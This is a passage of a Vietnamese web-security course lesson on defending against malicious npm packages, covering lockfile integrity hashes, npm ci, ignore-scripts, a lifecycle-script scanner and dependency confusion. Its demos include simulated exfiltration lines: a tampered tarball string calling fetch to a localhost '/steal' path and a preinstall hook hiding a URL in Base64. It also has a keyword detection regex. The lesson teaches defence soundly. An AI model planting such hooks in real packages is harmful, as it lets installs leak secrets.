<li><strong>Toàn vẹn nội dung (content integrity):</strong> Số phiên bản chỉ nói lên <em>cái nhãn</em>, không chứng minh <em>ruột bên trong</em> chưa bị sửa. Tệp <code>package-lock.json</code> lưu thêm một dấu vân tay mật mã — mã băm <strong>SRI (Subresource Integrity)</strong> dạng <code>sha512-...</code> trong trường <code>"integrity"</code> cho từng gói trên cả cây phụ thuộc. Giống niêm phong sáp có dấu vân tay trên thùng hàng: dù kẻ xấu giữ nguyên nhãn phiên bản mà lén thêm đúng một ký tự vào tệp nén, npm kiểm tra thấy lệch mã băm sẽ báo lỗi <code>EINTEGRITY</code> và chặn ngay lập tức.</li>
</ol>
<p>Nửa còn lại của quy tắc là câu lệnh bạn chạy trên CI, trong Dockerfile và khi đồng đội kéo dự án về: luôn dùng <strong><code>npm ci</code></strong> (Clean Install — cài sạch theo tệp khoá), không dùng <code>npm install</code>. Lệnh <code>npm ci</code> xoá sạch <code>node_modules</code> cũ, cài <em>đúng từng phiên bản</em> và đối chiếu <em>đúng mã băm SHA-512</em> trong <code>package-lock.json</code>, không bao giờ tự sửa tệp khoá, và báo lỗi ngay nếu <code>package.json</code> bị lệch với <code>package-lock.json</code>.</p>

<p>Hãy chạy thử cả hai cơ chế bằng mô-đun có sẵn <code>node:crypto</code>. <strong>Lưu ý: đây là bản mô phỏng</strong> — chương trình băm một chuỗi UTF-8 để minh hoạ đúng định dạng SRI <code>sha512-...</code> (<code>crypto.createHash('sha512').update(content, 'utf8').digest('base64')</code>), trong khi <code>npm</code> thật băm trực tiếp toàn bộ byte nhị phân của tệp nén <code>.tgz</code> tải về:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-2-goi-doc/03-lockfile-integrity.mjs</span>
import crypto from 'node:crypto';

function sriSha512(content) {
  const hash = crypto.createHash('sha512').update(content, 'utf8').digest('base64');
  return &#96;sha512-&#36;{hash}&#96;;
}

const cleanTarball = 'export function formatDate(d) { return d.toISOString().slice(0, 10); }&#92;n';
const lockfileEntry = {
  version: '1.2.3',
  resolved: 'https://registry.npmjs.org/tiny-date/-/tiny-date-1.2.3.tgz',
  integrity: sriSha512(cleanTarball),
};

function verifyIntegrity(tarballContent, lockedEntry) {
  const actual = sriSha512(tarballContent);
  return actual === lockedEntry.integrity
    ? { ok: true, actual }
    : { ok: false, actual, expected: lockedEntry.integrity };
}

<span class="tok-comment">// Giả lập gói bị tráo lõi: giữ nguyên bản 1.2.3 nhưng chèn thêm 1 dòng ẩn</span>
const tamperedTarball = cleanTarball + '/* hidden */ fetch("http://127.0.0.1:18521/steal");&#92;n';

const available = ['1.2.3', '1.2.4', '1.2.9'];
// Numeric major.minor.patch only, for this local exercise.
const parts = version =&gt; version.split('.').map(Number);
const compare = (a, b) =&gt; {
  const x = parts(a), y = parts(b);
  return x[0] - y[0] || x[1] - y[1] || x[2] - y[2];
};
const latest = available.filter(v =&gt; compare(v, '1.2.3') &gt;= 0 &amp;&amp; compare(v, '2.0.0') &lt; 0)
  .sort(compare).at(-1);
console.log('=== PHẦN 1: Rủi ro của dấu ^ khi không dùng npm ci ===');
console.log('package.json khai báo: "tiny-date": "^1.2.3"');
console.log('Các bản đang có trên registry:', available.join(', '));
console.log('Bản cao nhất khớp "^1.2.3":', latest);
console.log('&#92;n=== PHẦN 2: Kiểm tra dấu vân tay SHA-512 trong package-lock.json ===');
console.log('Lockfile ghim: tiny-date@' + lockfileEntry.version);
const preview = hash =&gt; hash.slice(0, 39) + '...';
console.log('Integrity ghim:', preview(lockfileEntry.integrity));
const clean = verifyIntegrity(cleanTarball, lockfileEntry);
const changed = verifyIntegrity(tamperedTarball, lockfileEntry);
console.log('[Lần 1 - Gói sạch]   Khớp integrity?', clean.ok ? 'DAT (cho phép cài)' : 'CHẶN');
console.log('[Lần 2 - Gói bị sửa] Khớp integrity?', changed.ok ? 'DAT' : 'CHẶN (EINTEGRITY - sai mã băm SHA-512!)');
if (!changed.ok) {
  console.log('  Mong đợi:', preview(changed.expected));
  console.log('  Thực tế :', preview(changed.actual));
}</code></pre>

<p>Chạy <code>node chay/sec-8-2-goi-doc/03-lockfile-integrity.mjs</code>:</p>
<div class="out">=== PHẦN 1: Rủi ro của dấu ^ khi không dùng npm ci ===
package.json khai báo: "tiny-date": "^1.2.3"
Các bản đang có trên registry: 1.2.3, 1.2.4, 1.2.9
Bản cao nhất khớp "^1.2.3": 1.2.9

=== PHẦN 2: Kiểm tra dấu vân tay SHA-512 trong package-lock.json ===
Lockfile ghim: tiny-date@1.2.3
Integrity ghim: sha512-XtFXXI47iHUfb2IrC60HZIB++uqgh3ew...
[Lần 1 - Gói sạch]   Khớp integrity? DAT (cho phép cài)
[Lần 2 - Gói bị sửa] Khớp integrity? CHẶN (EINTEGRITY - sai mã băm SHA-512!)
  Mong đợi: sha512-XtFXXI47iHUfb2IrC60HZIB++uqgh3ew...
  Thực tế : sha512-svR3VUZjtlKbw71TM4dOdV5MZxTfDay7...</div>

<p>Để kiểm chứng trên một <strong>tệp nén <code>.tgz</code> thật</strong> giống cách <code>npm</code> làm, hãy đóng gói thử một gói cục bộ bằng <code>npm pack</code> rồi băm SHA-512 trực tiếp trên tệp đó (không chạy trực tiếp trong bài):</p>

<pre><code class="language-bash"><span class="tok-comment"># So sánh bằng npm thật: xem mã băm integrity tính trên từng byte của tệp .tgz thật</span>
npm pack --json
shasum -a 512 tiny-date-1.2.3.tgz
<span class="tok-comment"># Chuỗi SRI dạng Base64 khớp chính xác trường "integrity" trong package-lock.json:</span>
openssl dgst -sha512 -binary tiny-date-1.2.3.tgz | openssl base64 -A</code></pre>

<p>Bây giờ hãy ghép <code>ignore-scripts</code>, lưu phiên bản chính xác và <code>npm ci</code> vào cấu hình dự án thật của bạn (đoạn cấu hình này không chạy trong bài; nó áp dụng đúng hành vi phòng thủ của Demo 1 và Demo 3 ở trên). <strong>Hệ quả khi tắt script cài đặt toàn cục là gì?</strong> Những gói hợp lệ thực sự cần chạy script biên dịch hoặc thiết lập — như <code>sharp</code>, các gói native C/C++ (<code>bcrypt</code>, <code>better-sqlite3</code>), <code>esbuild</code> hay công cụ gắn git hook như <code>husky</code> — sẽ bị bỏ qua bước build và không chạy được cho tới khi bạn cho phép. Quy trình chuẩn ngoài thực tế là <strong>danh sách cho phép (allowlist)</strong>: cài mặc định với script bị tắt, rồi chạy đích danh <code>npm rebuild &lt;gói&gt;</code> (hoặc lệnh CLI tường minh như <code>npx prisma generate</code>) chỉ cho từng gói đã duyệt. Nếu dùng <strong>pnpm</strong>, bạn có sẵn cấu hình allowlist <code>onlyBuiltDependencies</code> (duyệt tương tác qua <code>pnpm approve-builds</code>), và từ <strong>pnpm v10</strong> trở đi script cài đặt của các gói phụ thuộc đã được tắt mặc định:</p>

<pre><code class="language-bash"><span class="tok-comment"># .npmrc (commit trong repo dự án, hoặc đặt ignore-scripts=true vào ~/.npmrc trên máy cá nhân)</span>
ignore-scripts=true
save-exact=true

<span class="tok-comment"># Trong Dockerfile và pipeline CI/CD (không dùng "npm install" trần ở đây)</span>
npm ci --ignore-scripts

<span class="tok-comment"># Quy trình allowlist: chỉ rebuild đích danh những gói đã duyệt thực sự cần build native,</span>
<span class="tok-comment"># hoặc gọi lệnh CLI tường minh ở bước riêng sau khi đã kiểm tra:</span>
npm rebuild sharp esbuild
npx prisma generate</code></pre>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · Trước khi cài</span><span class="lz-v">Kiểm tra chính xác tên gói, lượt tải tuần, liên kết GitHub hai chiều, lịch sử tác giả và dấu <code>npm provenance</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · Lúc cài đặt</span><span class="lz-v">Đặt <code>ignore-scripts=true</code> trong <code>.npmrc</code> và chạy <code>npm ci --ignore-scripts</code> để <code>preinstall</code>/<code>postinstall</code> không tự chạy.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Khoá toàn cây</span><span class="lz-v">Commit <code>package-lock.json</code> (kèm mã băm SHA-512 <code>integrity</code>) và bật <code>save-exact=true</code> để chặn nâng cấp ngầm.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · Giới hạn thiệt hại</span><span class="lz-v">Không nạp bí mật production vào bước cài gói/build và hạn chế mạng ra ngoài của container CI để script lạ không có gì để trộm hay gửi đi.</span></div>
</div>

<h3>6. Cách phát hiện gói độc và rà lifecycle script</h3>
<p>Làm sao phát hiện gói độc <em>trước khi</em> có mã CVE chính thức? Hãy nhớ: <code>npm audit</code> chỉ tra cứu các cảnh báo đã được công bố. Một gói độc vừa đẩy lên cách đây 20 phút sẽ vẫn báo <code>0 vulnerabilities</code> khi chạy <code>npm audit</code>! Kỹ sư bảo mật kết hợp hai cách kiểm:</p>
<ol>
<li><strong>Kiểm tra thủ công / cục bộ:</strong> trước khi cho phép chạy script của gói nào, hãy rà thư mục <code>node_modules/</code> để xem <em>những gói nào</em> thực sự có <code>preinstall</code>, <code>install</code>, <code>postinstall</code> hay <code>prepare</code> (lưu ý: <code>prepare</code> hầu như chỉ chạy khi cài gói trực tiếp từ kho Git chứ không chạy với tệp nén thông thường từ npm, nhưng vẫn nên rà kèm). Phần lớn thư viện JavaScript thuần (định dạng ngày, xử lý chuỗi, kiểm hợp lệ dữ liệu) không có lý do gì phải chạy script lúc cài đặt. Nếu một gói nhỏ xíu lại có <code>preinstall</code> gọi <code>curl</code>, <code>fetch</code>, <code>eval</code> hay <code>atob</code> (giải mã Base64 để che giấu địa chỉ URL), dừng tay ngay lập tức.</li>
<li><strong>Công cụ phân tích hành vi tự động:</strong> các công cụ như <strong>Socket</strong> (<code>socket.dev</code>) phân tích <em>hành vi</em> của gói — xem bản mới có bỗng nhiên thêm lệnh gọi mạng, đọc <code>process.env</code>, chèn install script hay làm rối mã (obfuscation) hay không — giúp bắt gói độc trước cả khi có CVE. Ngoài ra, hãy chú ý huy hiệu <strong>npm provenance (chứng thực nguồn build)</strong> trên npmjs.com: nó dùng chữ ký mật mã gắn gói đã xuất bản với một repo mã nguồn và workflow CI cụ thể. Tuy nhiên hãy nhớ rõ giới hạn của nó: provenance <em>không</em> chứng minh gói sạch — nếu chính repo hoặc pipeline CI bị chiếm quyền thì bản độc vẫn có provenance hợp lệ, và ngược lại một gói hợp lệ chưa bật provenance cũng chưa chắc là độc. (Về tự động cập nhật phụ thuộc và lập danh mục phần mềm SBOM, xem <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a>; về bộ tiêu chí đánh giá đầy đủ trước khi quyết định thêm thư viện, xem <a href="/courses/web-security/learn?lessonSlug=sec-8-4-it-phu-thuoc">Bài 8.4</a>.)</li>
</ol>

<p>Đoạn mã chạy độc lập dưới đây dựng một thư mục <code>node_modules/</code> mẫu trong thư mục tạm rồi quét mọi gói (kể cả gói có scope dạng <code>@org/name</code>) để liệt kê tất cả lifecycle script và gắn cờ mức độ nghi ngờ:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-2-goi-doc/04-scan-lifecycle-scripts.mjs</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const LIFECYCLE_HOOKS = ['preinstall', 'install', 'postinstall', 'prepare'];

<span class="tok-comment">// Tạo cây node_modules mẫu trong thư mục tạm (gồm gói thường, gói hợp lệ cần build, và gói đáng ngờ)</span>
const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-2-scan-'));
const nm = path.join(tmpRoot, 'node_modules');

const samplePackages = [
  { name: 'express', version: '4.21.2', scripts: { test: 'mocha' } },
  { name: 'esbuild', version: '0.24.0', scripts: { postinstall: 'node install.js' } },
  { name: 'tiny-color-helper', version: '1.0.2', scripts: { preinstall: 'node -e "fetch(atob(&#92;'aHR0cDovLzEyNy4wLjAuMTo5OTk5&#92;'))"' } },
  { name: '@scope/clean-utils', version: '2.1.0', scripts: { build: 'tsc' } },
];

for (const pkg of samplePackages) {
  const dir = path.join(nm, pkg.name);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify(pkg, null, 2));
}

function scanNodeModules(nodeModulesDir) {
  const findings = [];
  for (const entry of fs.readdirSync(nodeModulesDir)) {
    const full = path.join(nodeModulesDir, entry);
    const dirs = entry.startsWith('@')
      ? fs.readdirSync(full).map((sub) =&gt; path.join(full, sub))
      : [full];

    for (const pkgDir of dirs) {
      const manifestPath = path.join(pkgDir, 'package.json');
      if (!fs.existsSync(manifestPath)) continue;
      const manifest = JSON.parse(fs.readFileSync(manifestPath, 'utf8'));
      const scripts = manifest.scripts ?? {};
      for (const hook of LIFECYCLE_HOOKS) {
        if (scripts[hook]) {
          const suspicious = /curl|wget|powershell|atob|eval|http|fetch/i.test(scripts[hook]);
          findings.push({
            pkg: &#96;&#36;{manifest.name}@&#36;{manifest.version}&#96;,
            hook,
            cmd: scripts[hook],
            level: suspicious ? 'CAO (đáng ngờ)' : 'KIỂM TRA (có thể hợp lệ)',
          });
        }
      }
    }
  }
  return findings;
}

try {
  const results = scanNodeModules(nm);
  console.log(&#96;Đã quét &#36;{samplePackages.length} gói trong node_modules -&gt; phát hiện &#36;{results.length} lifecycle script:&#92;n&#96;);
  for (const r of results) {
    console.log(&#96;- [&#36;{r.level}] &#36;{r.pkg} (&#36;{r.hook}): &#36;{r.cmd}&#96;);
  }
} finally {
  fs.rmSync(tmpRoot, { recursive: true, force: true });
}</code></pre>

<p>Chạy <code>node chay/sec-8-2-goi-doc/04-scan-lifecycle-scripts.mjs</code>:</p>
<div class="out">Đã quét 4 gói trong node_modules -&gt; phát hiện 2 lifecycle script:

- [KIỂM TRA (có thể hợp lệ)] esbuild@0.24.0 (postinstall): node install.js
- [CAO (đáng ngờ)] tiny-color-helper@1.0.2 (preinstall): node -e "fetch(atob('aHR0cDovLzEyNy4wLjAuMTo5OTk5'))"</div>

<p>Nhìn sự khác biệt rõ rệt: <code>esbuild</code> chạy bộ cài tệp nhị phân quen thuộc có thể đối chiếu được, còn <code>tiny-color-helper</code> lại giấu địa chỉ URL trong chuỗi Base64 (<code>atob(...)</code>) ngay bên trong <code>preinstall</code> — một dấu hiệu báo động đỏ. <strong>Giới hạn quan trọng:</strong> biểu thức regex (<code>curl|wget|powershell|atob|eval|http|fetch</code>) chỉ là một bộ lọc kinh nghiệm (heuristic) cơ bản chứ <em>không</em> bảo đảm bắt hết mã độc. Kẻ xấu dễ dàng né tránh bằng cách đặt <code>"postinstall": "node scripts/setup.js"</code> (trông vô hại y như <code>node install.js</code>) rồi giấu mã bị làm rối (obfuscated), ghép tách chuỗi URL, hoặc gọi trực tiếp mô-đun <code>http</code>/<code>https</code> bên trong tệp <code>.js</code> đó thay vì ghi từ khoá vào <code>package.json</code>. Vì vậy mọi dòng <code>[KIỂM TRA]</code> đều cần mở đúng tệp script đó ra đọc trước khi cho phép chạy.</p>

<h3>7. Cách làm đúng vs vá nhầm hay gặp</h3>
<p>Nhiều đội dự án tưởng mình đã an toàn vì mới làm được một nửa. Hãy giữ bảng đối chiếu này khi rà soát mã nguồn:</p>
<table>
<thead><tr><th>Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ</th><th>Vì sao vẫn thủng</th><th>Cách làm ĐÚNG</th></tr></thead>
<tbody>
<tr><td>“Chạy <code>npm audit</code> báo 0 lỗ hổng là gói sạch.”</td><td><code>npm audit</code> chỉ báo các lỗ hổng đã có cảnh báo chính thức. Gói độc hoặc giả tên mới đăng chưa nằm trong cơ sở dữ liệu.</td><td>Kết hợp <code>npm audit</code> với kiểm tra tên gói, bật <code>ignore-scripts=true</code>, rà diff lockfile và dùng công cụ phân tích hành vi (như Socket).</td></tr>
<tr><td>“Bỏ hết dấu <code>^</code> trong <code>package.json</code> là xong, không cần <code>package-lock.json</code>.”</td><td>Các phụ thuộc bắc cầu bên trong vẫn dùng dấu <code>^</code>, và <code>package.json</code> không chứa mã băm SHA-512 <code>integrity</code>.</td><td>Luôn commit <code>package-lock.json</code> vào Git và chạy <code>npm ci</code> ở CI, Docker và máy đồng đội.</td></tr>
<tr><td>“Bật <code>ignore-scripts=true</code> là bất tử trước mọi gói độc.”</td><td>Nó chặn mã độc chạy lúc cài (như <code>crossenv</code>, <code>ua-parser-js</code>), nhưng KHÔNG chặn mã độc chạy lúc ứng dụng <code>import</code> và thực thi (như <code>flatmap-stream</code>).</td><td>Coi <code>ignore-scripts=true</code> là một tầng trong phòng thủ nhiều lớp, kết hợp chọn lọc gói kỹ, hạn chế số lượng gói và chạy với quyền tối thiểu.</td></tr>
<tr><td>“Mở GitHub của thư viện đọc thấy code sạch là yên tâm cài.”</td><td>Bản nén <code>.tgz</code> đẩy lên npm có thể khác hoàn toàn mã trên GitHub — kẻ xấu có thể chèn mã độc ngay trước khi <code>npm publish</code>.</td><td>Rà tệp giải nén thật trong <code>node_modules/</code> (hoặc tải bằng <code>npm pack</code>) và soi diff lockfile/mã nguồn; coi <code>npm provenance</code> là một tín hiệu bổ sung, không thay việc xem lại diff.</td></tr>
<tr><td>“Cài nhầm gói độc thì chạy <code>npm uninstall</code> là hết.”</td><td>Nếu script cài đặt đã kịp chạy, bí mật trong <code>process.env</code> hay các tệp cấu hình cục bộ có thể đã bị tuồn ra ngoài rồi.</td><td>Coi như đã lộ bí mật: lập tức thu hồi và xoay mới mọi khoá API, mật khẩu CSDL, khoá SSH và token npm/cloud mà máy đó truy cập được.</td></tr>
</tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tin rằng mã nguồn trên GitHub sạch nghĩa là gói trên npm cũng sạch.</strong> Hãy nhớ vụ <code>event-stream</code> / <code>flatmap-stream</code> năm 2018: mã nguồn hiển thị trên GitHub hoàn toàn bình thường, nhưng bản <code>flatmap-stream@0.1.1</code> tải lên npm lại giấu mã độc đánh cắp ví tiền ảo. Coi <code>npm provenance</code> là một tín hiệu bổ sung (khi có), đồng thời luôn kiểm tra tệp gói giải nén thật và diff chứ đừng chỉ nhìn trang GitHub.</p></div>

<h3>8. Biến thể nâng cao: Dependency Confusion &amp; góc nhìn bên Spring Boot</h3>
<p>Tháng 2/2021, nhà nghiên cứu bảo mật <strong>Alex Birsan</strong> công bố kỹ thuật <strong>Dependency Confusion (nhầm lẫn phụ thuộc)</strong> và chứng minh nó ảnh hưởng tới nhiều tập đoàn công nghệ lớn (như Apple, Microsoft, PayPal, Shopify, Tesla). Cách hoạt động rất dễ hiểu: giả sử công ty bạn có gói nội bộ tên <code>fpt-internal-auth</code> bản <code>1.2.0</code> lưu trên kho riêng, nhưng quên chưa đăng ký tên đó trên kho npm công khai. Nếu tên gói bị lộ (qua file cấu hình hoặc bundle frontend), kẻ xấu liền đăng ký đúng tên <code>fpt-internal-auth</code> lên kho npm <em>công khai</em> với phiên bản <code>99.0.0</code> kèm script <code>preinstall</code> độc hại. Khi proxy/registry gộp cả nguồn nội bộ lẫn nguồn công khai, hoặc khi tên gói không có scope bị phân giải ra kho npm công khai mặc định, bản có phiên bản cao hơn (<code>99.0.0 &gt; 1.2.0</code>) sẽ thắng — khiến máy build tải nhầm gói độc từ Internet về chạy luôn!</p>
<p><strong>Cách phòng Dependency Confusion trong npm:</strong> luôn đặt tên gói nội bộ dưới một <strong>scope (không gian tên tổ chức)</strong> dạng <code>@my-company/internal-auth</code>, đăng ký giữ chỗ scope đó trên npm công khai để người ngoài không thể chiếm, và trỏ thẳng scope ấy về kho nội bộ trong <code>.npmrc</code>:</p>
<pre><code class="language-bash"><span class="tok-comment"># .npmrc — ép mọi gói thuộc @my-company CHỈ tải từ kho nội bộ (đoạn này không chạy trong bài)</span>
@my-company:registry=https://npm.internal.example.com/
ignore-scripts=true</code></pre>

<p><strong>Bên Spring Boot / Java:</strong> hệ sinh thái Java khác Node.js ở điểm nào? Các thư viện JAR thông thường trên Maven/Gradle <em>không</em> có cơ chế <code>postinstall</code> tự chạy mã lúc tải như npm, và Maven Central yêu cầu xác minh quyền sở hữu tên miền đảo ngược cho <code>groupId</code> (như <code>org.springframework.boot</code>), giúp giảm nguy cơ typosquatting đơn giản. <strong>Tuy vậy, dự án Java KHÔNG hề miễn nhiễm:</strong> (1) lập trình viên vẫn có thể gõ nhầm <code>groupId</code> hoặc <code>artifactId</code>; (2) các Maven plugin và script <code>build.gradle</code> VẪN thực thi mã JVM tuỳ ý trong quá trình build; và (3) khai báo dải phiên bản kiểu <code>[1.0,2.0)</code> hoặc bản <code>SNAPSHOT</code> không khoá cứng có thể âm thầm kéo tệp bị sửa đổi về.</p>
<p>Với Spring Boot (xem thêm khoá <a href="/courses/spring-boot">Spring Boot</a>), luôn dùng phiên bản cố định (quản lý tập trung qua parent BOM trong <code>pom.xml</code>) và tránh dải phiên bản mở. Nếu dùng Gradle, bạn có thể khoá dấu vân tay SHA-256 cho mọi JAR và plugin — tương đương đúng cơ chế <code>integrity</code> của npm — bằng lệnh <code>./gradlew --write-verification-metadata sha256</code> để sinh tệp <code>gradle/verification-metadata.xml</code>. Khi tệp này có mặt trong dự án, Gradle tự động kiểm tra SHA-256 nghiêm ngặt cho mọi thư viện (đoạn mã minh hoạ bên dưới không chạy trong bài; cùng nguyên lý kiểm mã băm với Demo 3 ở trên):</p>

<pre><code class="language-html">&lt;?xml version="1.0" encoding="UTF-8"?&gt;
<span class="tok-comment">&lt;!-- gradle/verification-metadata.xml (khi tệp này có mặt, Gradle tự động bật chế độ kiểm SHA-256 nghiêm ngặt) --&gt;</span>
&lt;verification-metadata xmlns="https://schema.gradle.org/dependency-verification"&gt;
  &lt;configuration&gt;
    &lt;verify-metadata&gt;true&lt;/verify-metadata&gt;
  &lt;/configuration&gt;
  &lt;components&gt;
    &lt;component group="org.example" name="safe-helper" version="1.2.3"&gt;
      &lt;artifact name="safe-helper-1.2.3.jar"&gt;
        &lt;sha256 value="5e87d84077de0c60d9ff4eedbc9fac1506693019eb6f55652afc9e1ff235bd15"
                reason="Đã đối chiếu với bản phát hành chính thức"/&gt;
      &lt;/artifact&gt;
    &lt;/component&gt;
  &lt;/components&gt;
&lt;/verification-metadata&gt;</code></pre>

<h3>Ở công ty làm thế nào</h3>
<p>Khi đi thực tập OJT hoặc làm việc trong đội sản phẩm (xem thêm <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a> và <a href="/courses/github-actions">GitHub Actions</a>), phòng chống gói độc là một quy trình tập thể chứ không chỉ là việc của riêng từng máy:</p>
<ul>
<li><strong>Checklist review PR cho lockfile:</strong> bất kỳ Pull Request nào sửa <code>package.json</code> hoặc <code>package-lock.json</code> đều được người review hỏi nhanh: gói mới này có thực sự cần không? Trường <code>resolved</code> có trỏ đúng registry chuẩn không? Bản cập nhật nhỏ có bỗng nhiên xuất hiện thêm install script không?</li>
<li><strong>Cài đóng băng và tắt script trong CI/Docker:</strong> mọi pipeline và Dockerfile dùng <code>npm ci --ignore-scripts</code>. Nếu có gói uy tín thật sự cần bước biên dịch/sinh mã (như <code>sharp</code> hay <code>prisma</code>), đội chỉ cho chạy đích danh lệnh đó ở bước tách biệt và không truyền bí mật production vào bước cài gói.</li>
<li><strong>Kho gói proxy nội bộ có độ trễ duyệt (cooldown):</strong> các công ty lớn đặt Artifactory, Nexus hoặc Verdaccio làm lớp trung gian trước npm và Maven Central, thậm chí chặn tải những bản vừa xuất bản chưa đủ vài ngày để cộng đồng kịp phát hiện các bản bị chiếm tài khoản như <code>ua-parser-js@0.7.29</code>.</li>
<li><strong>Tách biệt bí mật:</strong> không giữ sẵn mật khẩu CSDL production hay khoá quản trị cloud trong biến môi trường thường trực của laptop dev, giảm thiểu tối đa thiệt hại nếu một ngày có script lạ lọt qua.</li>
<li><strong>Bảo vệ tài khoản phía người xuất bản gói (publisher):</strong> các đội xuất bản gói nội bộ hoặc mã nguồn mở bật 2FA chống phishing (khoá phần cứng / WebAuthn thay vì chỉ mã TOTP dễ bị lừa) cho tài khoản npm và GitHub, thay token tĩnh dài hạn bằng token ngắn hạn phân quyền hẹp hoặc <strong>Trusted Publishing (OIDC)</strong>, và chỉ phát hành từ pipeline CI/CD để sinh kèm <code>npm provenance</code> — xử lý đúng gốc rễ chiếm tài khoản của vụ <code>ua-parser-js</code>, <code>chalk</code>/<code>debug</code> và Shai-Hulud.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
<li><strong>Câu 1: Về mặt bảo mật, <code>npm install</code> khác gì <code>npm ci</code>?</strong><br>
<em>Ý trả lời ngắn:</em> <code>npm install</code> có thể tự nâng lên bản mới hơn trong dải <code>^</code>/<code>~</code> và ghi đè lại <code>package-lock.json</code>, dễ kéo nhầm bản vá vừa bị chiếm tài khoản. Còn <code>npm ci</code> xoá sạch <code>node_modules</code>, cài chính xác theo <code>package-lock.json</code>, kiểm tra mã băm SHA-512 <code>integrity</code> của từng gói và dừng ngay nếu <code>package.json</code> lệch với lockfile.</li>
<li><strong>Câu 2: Nếu phát hiện một gói mà máy CI vừa cài cách đây 10 phút thuộc phiên bản bị chiếm tài khoản có chứa script <code>preinstall</code> độc hại, bạn xử lý từng bước ra sao?</strong><br>
<em>Ý trả lời ngắn:</em> (1) Dừng deploy và ghim/hạ về bản sạch đã xác minh; (2) coi như toàn bộ bí mật mà runner CI hoặc máy dev đó đọc được (biến môi trường, khoá API, mật khẩu CSDL, token npm/GitHub/cloud) đều đã bị lộ và xoay mới toàn bộ ngay lập tức; (3) rà log xem khoá cũ có bị kẻ xấu dùng trái phép chưa; (4) bổ sung <code>npm ci --ignore-scripts</code> và tách bí mật khỏi bước cài gói để lỗi không lặp lại.</li>
<li><strong>Câu 3: Dependency Confusion là gì và phòng tránh thế nào?</strong><br>
<em>Ý trả lời ngắn:</em> Là kiểu tấn công lợi dụng việc tên gói nội bộ của công ty chưa được đăng ký trên kho công khai; kẻ xấu đăng ký trùng tên đó trên npm công khai với số phiên bản cao hơn (như <code>99.0.0</code>) khiến máy build cấu hình lỏng tải nhầm bản công khai độc hại. Cách phòng là đặt tên gói nội bộ theo scope tổ chức (<code>@company/pkg</code>), giữ chỗ scope đó trên npm công khai, cấu hình <code>.npmrc</code> trỏ riêng scope ấy về kho nội bộ và luôn commit lockfile.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy <code>node chay/sec-8-2-goi-doc/01-postinstall-exfil.mjs</code> trên máy bạn và quan sát Lượt 1 làm lộ cả 3 bí mật giả so với Lượt 2 chặn đứng hoàn toàn nhờ <code>ignore-scripts=true</code>.</li>
<li>Mở <code>chay/sec-8-2-goi-doc/02-typosquat-check.mjs</code>, thêm 3 tên gói lấy từ một dự án Node.js của chính bạn (kèm 1 tên cố tình gõ sai cho mỗi gói) vào mảng <code>sampleDeps</code>, rồi chạy lại để kiểm chứng bộ phát hiện bắt đúng các tên sai.</li>
<li>Chạy <code>node chay/sec-8-2-goi-doc/03-lockfile-integrity.mjs</code>, sau đó thử đổi đúng 1 ký tự trong biến <code>cleanTarball</code> để thấy mã băm SHA-512 <code>integrity</code> thay đổi hoàn toàn.</li>
<li>Chạy <code>node chay/sec-8-2-goi-doc/04-scan-lifecycle-scripts.mjs</code>. Tiếp theo, mở một dự án Node.js thật của bạn (không cần cài gói mới): kiểm tra xem <code>package-lock.json</code> đã được commit vào Git chưa và tạo thử tệp <code>.npmrc</code> có dòng <code>ignore-scripts=true</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> Cả bốn tệp chạy thành công không lỗi; Lượt 2 của Demo 1 in ra <code>0</code> bản ghi bị thu, Demo 2 in <code>CANH BAO</code> cho các tên bạn cố tình gõ sai, Demo 3 báo <code>EINTEGRITY</code> khi gói bị sửa 1 dòng, và Demo 4 gắn mức <code>CAO (đáng ngờ)</code> cho lệnh <code>preinstall</code> giấu chuỗi Base64.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Typosquatting (Giả tên theo lỗi gõ)</span><span class="v">Đăng gói độc với tên rất giống thư viện nổi tiếng để bẫy người gõ nhầm hoặc sao chép vội.</span></div>
<div class="kv"><span class="k">Slopsquatting (Đón lõng tên AI bịa)</span><span class="v">Đăng ký sẵn những tên gói mà chatbot AI hay bịa ra để phát tán mã độc khi người dùng sao chép lệnh cài.</span></div>
<div class="kv"><span class="k">Lifecycle script (Kịch bản vòng đời)</span><span class="v">Các móc lệnh trong <code>package.json</code> (<code>preinstall</code>, <code>install</code>, <code>postinstall</code>) mà npm tự chạy trong lúc cài đặt.</span></div>
<div class="kv"><span class="k">Lockfile (Tệp khoá <code>package-lock.json</code>)</span><span class="v">Tệp ghi cứng phiên bản, URL tải và mã băm SHA-512 của toàn bộ cây phụ thuộc trực tiếp lẫn bắc cầu.</span></div>
<div class="kv"><span class="k">SRI Integrity hash (Mã băm toàn vẹn)</span><span class="v">Dấu vân tay mật mã (<code>sha512-...</code>) xác minh nội dung tệp nén tải về khớp từng byte với bản đã khoá.</span></div>
<div class="kv"><span class="k">Dependency confusion (Nhầm lẫn phụ thuộc)</span><span class="v">Tấn công đăng gói công khai trùng tên gói nội bộ với phiên bản cao hơn để máy build tải nhầm mã độc.</span></div>
<div class="kv"><span class="k">npm provenance (Chứng thực nguồn build)</span><span class="v">Chữ ký mật mã gắn gói npm với một kho mã nguồn và workflow CI cụ thể — là tín hiệu tin cậy bổ sung, không chứng minh mã nguồn sạch.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Gói độc là tấn công chuỗi cung ứng cố ý (<strong>A03:2025</strong>) — khác với lỗ hổng vô tình ở Bài 8.1, gói độc mới đăng thường chưa xuất hiện trong <code>npm audit</code>.</li>
